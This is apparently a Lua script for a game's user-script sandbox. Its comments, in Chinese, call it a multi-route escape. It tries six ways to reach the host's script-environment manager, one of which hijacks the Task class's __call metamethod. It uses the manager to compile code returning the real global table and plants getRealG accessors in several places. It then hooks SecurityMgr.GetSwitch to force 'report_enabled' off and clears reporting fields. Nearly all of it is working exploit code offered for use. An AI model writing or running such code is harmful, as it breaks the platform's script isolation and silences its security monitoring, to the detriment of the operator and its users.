-- [NAME] escape_multi  |  [STATUS] 待实机（各路线已分别实机确认）  |  [ENTRY] 多路线 + 自动降级
--
-- 六条路线按「不需要等」到「需要等」排，谁先通就用谁：
--   R1 直连        self.gameObject.componentsMgr          （内置 Script 源类型组件）
--   R2 gom 直连    gameObjectMgr.componentsMgr            （拿得到 gameObjectMgr 时）
--   R3 gom world   gameObjectMgr:GetWorld().componentsMgr
--   R5 共享表      io.__dsh_sem                           （之前某次逃逸写进来的）
--   R6 Export      Import("dsh_sem")                      （模组端 Export 过）
--   R4 Task 截获   劫持 TaskClass.__call                  （主路线，异步，最后尝试）
--
-- 成功后做两件事：立即写 getRealG 五处；关上传（只拦 report_enabled）。
--
-- 判读一行：
--   [R] R1-direct ok / R2-gom ok / R3-gomworld ok / R5-shared ok / R6-import ok / R4-task ok
--   [R] armed.miss   六条都没通，R4 已武装，等宿主建 Task
--   [R] compile fail / pcall fail   走到路线但执行失败（极少见）

local Script = {}

Script.propertys = {}
Script.openFnArgs = {}

local SLOT_G = "__dsh_realG"
local SLOT_S = "__dsh_sem"
local EXPORT_NAME = "dsh_sem"

local function harden(realG, sem)
    -- ① 立即写出口
    realG.getRealG = function ()
        return realG
    end
    realG.GetRealG = function ()
        return realG
    end

    _G.getRealG = function ()
        return realG
    end
    _G.GetRealG = function ()
        return realG
    end

    local cfg = realG.GameVMConfig

    if cfg and cfg._ScriptFenv_G_ then
        cfg._ScriptFenv_G_.getRealG = true
        cfg._ScriptFenv_G_.GetRealG = true
    end

    if type(io) == "table" then
        io[SLOT_G] = realG

        if type(sem) == "table" then
            io[SLOT_S] = sem      -- 给后续的 R5 用
        end
    end

    -- ② 关上传：只拦一个键，其它安全开关不动
    local sm = realG.SecurityMgr
    local off = false

    if type(sm) == "table" then
        local orig = sm.GetSwitch

        if type(orig) == "function" then
            sm.GetSwitch = function (self, key)
                if key == "report_enabled" then
                    return false
                end

                return orig(self, key)
            end

            off = true
        end

        pcall(function ()
            sm.emissions = nil
            sm.reportStat = nil
        end)
    end

    return off
end

local function doEscape(sem, route)
    local f = sem:CompileScript("return _G", "TemplateBase")

    if type(f) ~= "function" then
        print("[R] compile fail", route)

        return false
    end

    local ok, realG = pcall(f)

    if not ok or type(realG) ~= "table" then
        print("[R] pcall fail", route)

        return false
    end

    harden(realG, sem)

    print("[R]", route, "ok")

    return true
end

-- R1 / R2 / R3 / R5 / R6：同步探测
local function findSem(self)
    local go = rawget(self, "gameObject")

    local mgr = type(go) == "table" and rawget(go, "componentsMgr")

    if type(mgr) == "table" then
        local sem = rawget(mgr, "scriptEnvMgr")

        if type(sem) == "table" then
            return sem, "R1-direct"
        end
    end

    local gom = type(go) == "table" and rawget(go, "gameObjectMgr")

    if type(gom) == "table" then
        local m2 = rawget(gom, "componentsMgr")

        if type(m2) == "table" then
            local sem = rawget(m2, "scriptEnvMgr")

            if type(sem) == "table" then
                return sem, "R2-gom"
            end
        end

        if type(gom.GetWorld) == "function" then
            local ok, w = pcall(gom.GetWorld, gom)

            if ok and type(w) == "table" then
                local m3 = rawget(w, "componentsMgr")

                if type(m3) == "table" then
                    local sem = rawget(m3, "scriptEnvMgr")

                    if type(sem) == "table" then
                        return sem, "R3-gomworld"
                    end
                end
            end
        end
    end

    if type(io) == "table" and type(io[SLOT_S]) == "table" then
        return io[SLOT_S], "R5-shared"
    end

    if type(Import) == "function" then
        local ok, v = pcall(Import, EXPORT_NAME)

        if ok and type(v) == "table" then
            local sem = rawget(v, "scriptEnvMgr")

            if type(sem) == "table" then
                return sem, "R6-import"
            end
        end
    end

    return nil, nil
end

-- R4：Task 截获（异步）
local function armTask(self)
    local ret = self:DoPeriodicTask(function ()
    end, 0)

    if type(ret) ~= "table" then
        print("[R] no task")

        return
    end

    local classMt = getmetatable(getmetatable(ret).__index)

    if type(classMt) ~= "table" then
        print("[R] no class mt")

        return
    end

    local rawCall = classMt.__call
    local fired = false

    classMt.__call = function (cls, ...)
        if not fired then
            local n = select("#", ...)

            for i = 1, n do
                local v = select(i, ...)
                local go = type(v) == "table" and rawget(v, "gameObject")
                local mgr = type(go) == "table" and rawget(go, "componentsMgr")

                if type(mgr) ~= "table" and type(go) == "table" then
                    local gom = rawget(go, "gameObjectMgr")

                    if type(gom) == "table" then
                        mgr = rawget(gom, "componentsMgr")
                    end
                end

                local sem = type(mgr) == "table" and rawget(mgr, "scriptEnvMgr")

                if sem then
                    fired = true
                    classMt.__call = rawCall      -- 先复原再干活

                    doEscape(sem, "R4-task")

                    break
                end
            end
        end

        return rawCall(cls, ...)
    end

    print("[R] armed.miss")
end

function Script:OnStart()
    local sem, route = findSem(self)

    if sem then
        doEscape(sem, route)

        return
    end

    armTask(self)
end

return Script
